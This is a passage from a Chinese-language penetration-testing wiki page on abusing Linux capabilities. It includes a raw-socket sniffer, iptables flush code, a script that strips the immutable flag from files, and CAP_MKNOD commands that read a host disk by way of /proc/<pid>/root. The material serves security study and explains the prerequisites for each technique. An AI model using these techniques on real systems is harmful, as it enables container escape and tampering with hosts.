s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 2**30)
s.bind(("lo",0x0003))

flag=""
count=0
while True:
    frame=s.recv(4096)
    ip_header=struct.unpack("!BBHHHBBH4s4s",frame[14:34])
    proto=ip_header[6]
    ip_header_size = (ip_header[0] & 0b1111) * 4
    if(proto==6):
        protocol="TCP"
        tcp_header_packed = frame[ 14 + ip_header_size : 34 + ip_header_size]
        tcp_header = struct.unpack("!HHLLHHHH", tcp_header_packed)
        dst_port=tcp_header[0]
        src_port=tcp_header[1]
        flag=" FLAGS: "+getFlag(tcp_header[4])

    elif(proto==17):
        protocol="UDP"
        udp_header_packed_ports = frame[ 14 + ip_header_size : 18 + ip_header_size]
        udp_header_ports=struct.unpack("!HH",udp_header_packed_ports)
        dst_port=udp_header[0]
        src_port=udp_header[1]

    if (proto == 17 or proto == 6):
        print("Packet: " + str(count) + " Protocol: " + protocol + " Destination Port: " + str(dst_port) + " Source Port: " + str(src_port) + flag)
        count=count+1
```

## CAP_NET_ADMIN + CAP_NET_RAW

[**CAP_NET_ADMIN**](https://man7.org/linux/man-pages/man7/capabilities.7.html) 授予持有者**更改网络配置**的权限，包括当前网络命名空间中的防火墙设置、路由表、套接字权限和网络接口设置。它还可以在该命名空间中的接口上启用混杂模式；这可能会暴露发送到该接口的流量，但本身并不允许嗅探其他网络命名空间中的任意接口。<sup>[[14]](#references)</sup>

这些操作会影响进程的**当前网络命名空间**。控制主机网络状态需要 `--network=host`、Kubernetes 的 `hostNetwork: true`，或单独的命名空间进入原语。单独的 `CAP_NET_RAW` 并非通用的主机 shell，但它曾参与一种有记录的、特定于协议的逃逸：历史上的 GCE 攻击链结合了 root 权限、主机网络命名空间、`CAP_NET_ADMIN`、`CAP_NET_RAW`、明文元数据流量，以及一个可通过竞态利用的来宾代理请求，以注入 SSH 密钥。有关完整的前提条件和现代 HTTPS 元数据的注意事项，请参阅 [GCP - Docker 网络逃逸](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/gcp-network-docker-escape.html)。

**二进制文件示例**

假设 **python 二进制文件**具有这些能力。

```python
#Dump iptables filter table rules
import iptc
import pprint
json=iptc.easy.dump_table('filter',ipv6=False)
pprint.pprint(json)

#Flush iptables filter table
import iptc
iptc.easy.flush_table('filter')
```

## CAP_LINUX_IMMUTABLE

**此能力允许修改 inode 标志，例如 immutable 和 append-only。** 它不会直接赋予更广泛的提权能力。<sup>[[14]](#references)</sup>

**二进制文件示例**

如果你发现某个文件是不可变的，而 python 具有此能力，就可以**移除不可变属性，使文件变为可修改状态：**

```python
#Check that the file is imutable
lsattr file.sh
----i---------e--- backup.sh
```

```python
# Python code to remove the immutable flag and allow modifications
import fcntl
import os
import struct

FS_IMMUTABLE_FL = 0x00000010
FS_IOC_GETFLAGS = 0x80086601
FS_IOC_SETFLAGS = 0x40086602

fd = os.open('/path/to/file.sh', os.O_RDONLY)
flags = struct.unpack('i', fcntl.ioctl(fd, FS_IOC_GETFLAGS, struct.pack('i', 0)))[0]
fcntl.ioctl(fd, FS_IOC_SETFLAGS, struct.pack('i', flags & ~FS_IMMUTABLE_FL))
os.close(fd)

with open('/path/to/file.sh', 'a') as f:
    f.write('New content for the file\n')
```

`FS_IOC_GETFLAGS` 和 `FS_IOC_SETFLAGS` 操作可读取和更新 inode 标志；`FS_IMMUTABLE_FL` 是此示例中被清除的不可变标志。<sup>[[27]](#references)</sup>

> [!TIP]
> 请注意，通常可使用以下方式设置和移除此不可变属性：
>
> ```bash
> sudo chattr +i file.txt
> sudo chattr -i file.txt
> ```

## CAP_SYS_CHROOT

[**CAP_SYS_CHROOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html)允许执行`chroot(2)`系统调用，这可能使人利用已知技术逃出构造不严谨的`chroot(2)`监狱。<sup>[[11]](#references)[[14]](#references)</sup>

这是**逃出 chroot 监狱的能力，并非独立的容器逃逸到主机的能力**。它既不会暴露主机文件系统，也不会绕过其权限。如果主机根目录已挂载或可通过`/proc/<pid>/root`访问，`chroot()`只是将该现有目录树设为进程的路径名根目录。此外，要使用`setns(2)`更改挂载命名空间，调用者的用户命名空间中必须同时具有`CAP_SYS_CHROOT`和`CAP_SYS_ADMIN`，并且拥有目标挂载命名空间的用户命名空间中也必须具有`CAP_SYS_ADMIN`。<sup>[[14]](#references)</sup>

- [如何从各种 chroot 方案中逃逸](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf)。<sup>[[11]](#references)</sup>
- [chw00t：chroot 逃逸工具](https://github.com/earthquake/chw00t/)

## CAP_SYS_BOOT

[**CAP_SYS_BOOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html)允许执行`reboot(2)`系统调用以重启系统，包括`LINUX_REBOOT_CMD_RESTART2`等命令；它还可用于执行`kexec_load(2)`；从 Linux 3.17 起，也可执行`kexec_file_load(2)`，分别用于加载新的内核或经过签名的崩溃内核。<sup>[[14]](#references)</sup>

在私有 PID 命名空间中，受支持的`reboot()`请求会终止该命名空间的 init 进程，而不是重启主机。因此，若要影响主机重启，必须位于初始 PID 命名空间中，通常需要共享主机 PID 命名空间。基于 kexec 接管系统还需要兼容的映像、可用的系统调用，以及宽松的 lockdown 和签名策略。不要仅为验证此能力而在共享主机上触发这两种操作中的任何一种：

```bash
capsh --print | grep cap_sys_boot
readlink /proc/self/ns/pid /proc/1/ns/pid
command -v kexec 2>/dev/null
cat /sys/kernel/security/lockdown 2>/dev/null
```

## CAP_SYSLOG

在 Linux 2.6.37 中，[**CAP_SYSLOG**](https://man7.org/linux/man-pages/man7/capabilities.7.html)从更宽泛的**CAP_SYS_ADMIN**中分离出来，专门授予使用`syslog(2)`调用的能力。当`kptr_restrict`设置为 1 时，此功能可通过`/proc`及类似接口查看内核地址；该设置控制内核地址的暴露程度。从 Linux 2.6.39 起，`kptr_restrict`的默认值为 0，也就是说内核地址会暴露出来，不过出于安全考虑，许多发行版会将其设为 1（隐藏地址，但 uid 0 除外）或 2（始终隐藏地址）。<sup>[[14]](#references)</sup>

此外，当`dmesg_restrict`设为 1 时，**CAP_SYSLOG**允许访问`dmesg`输出。尽管有所变化，出于历史原因，**CAP_SYS_ADMIN**仍保留执行`syslog`操作的能力。<sup>[[14]](#references)</sup>

## CAP_MKNOD

[**CAP_MKNOD**](https://man7.org/linux/man-pages/man7/capabilities.7.html)扩展了`mknod`系统调用的功能，使其不仅能创建普通文件、FIFO（命名管道）或 UNIX 域套接字，还能创建特殊文件，包括：<sup>[[14]](#references)</sup>

- **S_IFCHR**：字符特殊文件，例如终端设备。
- **S_IFBLK**：块特殊文件，例如磁盘设备。

此能力适用于需要创建设备文件（包括字符设备或块设备）的进程。<sup>[[14]](#references)</sup>

该能力包含在 Docker 文档所列的默认能力集中；应核实实际运行时配置，而不要假定每种部署都使用相同的默认值（[Moby 默认能力列表](https://github.com/moby/moby/blob/master/oci/caps/defaults.go#L6-L19)）。<sup>[[19]](#references)</sup>

对于容器逃逸，`CAP_MKNOD`可以创建指向真实主机设备的缺失句柄，但它**不会**创建设备本身，也**不会**绕过设备 cgroup。完整的利用链需要：

1. 在初始用户命名空间中具有有效的`CAP_MKNOD`，因为设备创建不受命名空间隔离。
2. 真实主机设备的正确块设备或字符设备类型，以及主设备号/次设备号。
3. 设备 cgroup 允许打开该设备。
4. 兼容且能识别文件系统的读取器，或者挂载块设备文件系统所需的 `CAP_SYS_ADMIN`。
5. 文件系统和 LSM 允许创建并使用该设备节点。

对于主设备号/次设备号为 `252:1` 的 ext 系列实验块设备，只读验证如下：

```bash
mknod /dev/ht-node-root b 252 1
ls -l /dev/ht-node-root
debugfs -R 'cat /etc/hostname' /dev/ht-node-root
rm /dev/ht-node-root
```

将这些数字替换为 `/sys/class/block/<device>/dev` 报告的值。如果成功创建设备节点，但打开时返回 `Operation not permitted`，说明设备 cgroup 仍在阻止访问。对于仅具有 Docker 默认 `CAP_MKNOD`、却没有显式设备许可的容器，这属于正常结果。

此外，还有一种截然不同的**双立足点本地权限提升**技术，不能与直接访问容器设备相混淆。与初始用户命名空间共享命名空间的容器中的 root 进程可以创建设备块节点，而主机上 UID 匹配的非特权 shell 则通过 `/proc/<container-pid>/root` 打开该节点。此时，打开操作会依据主机 shell 所属的 cgroup 进行评估，因此容器的设备 cgroup 拒绝规则不再能保护该设备。<sup>[[7]](#references)</sup>

在容器内创建设备节点，并让一个进程以现有主机立足点的 UID 持续运行：

```bash
host_uid=1000 # Replace with the UID of the existing unprivileged host shell.
mknod /dev/ht-node-root b 252 1 # Replace with the real host device numbers.
chown "$host_uid" /dev/ht-node-root
chmod 600 /dev/ht-node-root
bridge_user=$(getent passwd "$host_uid" | cut -d: -f1)
if [ -z "$bridge_user" ]; then
  useradd -u "$host_uid" -M htbridge
  bridge_user=htbridge
fi
su -s /bin/sh "$bridge_user" -c 'sleep 600'
```

在具有该 UID 的现有主机 shell 中，找出休眠容器进程在主机上的 PID，并将其 procfs 根目录用作设备路径：

```bash
container_pid=<host-pid-of-the-matching-uid-process>
stat "/proc/${container_pid}/root/dev/ht-node-root"
debugfs -R 'cat /etc/hostname' "/proc/${container_pid}/root/dev/ht-node-root"
```

这条链路要求具备两个立足点、身份映射或共享的用户命名空间、遍历目标 `/proc/<pid>/root` 的权限、主设备号/次设备号正确的真实设备，以及允许打开操作的外层 cgroup。`hidepid`、ptrace 访问规则、LSM、文件系统不兼容或用户命名空间重映射都可能破坏这条链路。这种历史上的技术之所以有价值，正是因为它解释了 `/proc/<pid>/root` 如何绕过*容器的*设备 cgroup 限制；它并不意味着 `CAP_MKNOD` 单独就能逃出正常隔离的容器。<sup>[[7]](#references)</sup>

### CAP_SETPCAP

在支持文件能力的当前 Linux 内核上，**`CAP_SETPCAP`** 允许线程将其能力边界集中的能力加入其可继承集、从能力边界集中删除能力，并更改其 securebits。它不允许进程随意向另一个进程授予能力；这种行为仅适用于不支持文件能力、早于 2.6.25 的内核。<sup>[[14]](#references)</sup>

`capset()` 系统调用可以调整线程自身的有效集、许可集和可继承集，但新的许可集不能包含现有许可集之外的能力，而对可继承集的更新仍受内核限制。<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [AttackDefense（Pentester Academy）- Linux 能力权限提升实验](https://attackdefense.pentesteracademy.com)
- [2] [Hacker's Grimoire - Linux 权限提升](https://vulp3cula.gitbook.io/hackers-grimoire/post-exploitation/privesc-linux)
- [3] [Linux 容器基础：能力](https://www.schutzwerk.com/en/43/posts/linux_container_capabilities/)
- [4] [Linux 能力入门](https://linux-audit.com/linux-capabilities-101/)
- [5] [利用 Linux 能力](https://www.linuxjournal.com/article/5737)
- [6] [过多的能力](https://0xn3va.gitbook.io/cheat-sheets/container/escaping/excessive-capabilities#cap_sys_module)
- [7] [通过 /proc/pid/root 滥用对挂载命名空间的访问](https://labs.reversec.com/posts/2020/06/abusing-access-to-mount-namespaces-through-procpidroot)
- [8] [Linux 能力：存在的原因及其工作原理](https://blog.container-solutions.com/linux-capabilities-why-they-exist-and-how-they-work)
- [9] [了解 Linux 中的能力](https://blog.ploetzli.ch/2014/understanding-linux-capabilities/)
- [10] [ptrace 获准时绕过 seccomp 的 PoC](https://gist.github.com/thejh/8346f47e359adecd1d53)
- [11] [如何逃逸各种 chroot 方案](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf)
- [12] [shocker.c - Sebastian Krahmer 编写的原始 CAP_DAC_READ_SEARCH Docker 逃逸漏洞利用程序](http://stealth.openwall.net/xSports/shocker.c)
- [13] [Docker breakout exploit analysis](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3)
- [14] [capabilities(7) - Linux 手册页](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [15] [proc_pid_status(5) - Linux 手册页](https://man7.org/linux/man-pages/man5/proc_pid_status.5.html)
- [16] [pam_cap(8) - Linux 手册页](https://man7.org/linux/man-pages/man8/pam_cap.8.html)
- [17] [capability.conf(5) - Ubuntu 手册页](https://manpages.ubuntu.com/manpages/bionic/man5/capability.conf.5.html)
- [18] [systemd.exec(5) - Linux 手册页](https://man7.org/linux/man-pages/man5/systemd.exec.5.html)
- [19] [运行容器 - Docker 文档](https://docs.docker.com/engine/containers/run/)
- [20] [docker container run - Docker Docs](https://docs.docker.com/reference/cli/docker/container/run)
- [21] [cap_text_formats(7) - Linux 手册页](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html)
- [22] [getpcaps(8) - Linux 手册页](https://man7.org/linux/man-pages/man8/getpcaps.8.html)
- [23] [getcap(8) - Linux 手册页](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [24] [amicontained](https://github.com/genuinetools/amicontained)
- [25] [setcap(8) - Linux 手册页](https://man7.org/linux/man-pages/man8/setcap.8.html)
- [26] [capsh(1) - Linux 手册页](https://man7.org/linux/man-pages/man1/capsh.1.html)
- [27] [ioctl_iflags(2) - Linux 手册页](https://man7.org/linux/man-pages/man2/ioctl_iflags.2.html)

{{#include ../../banners/hacktricks-training.md}}
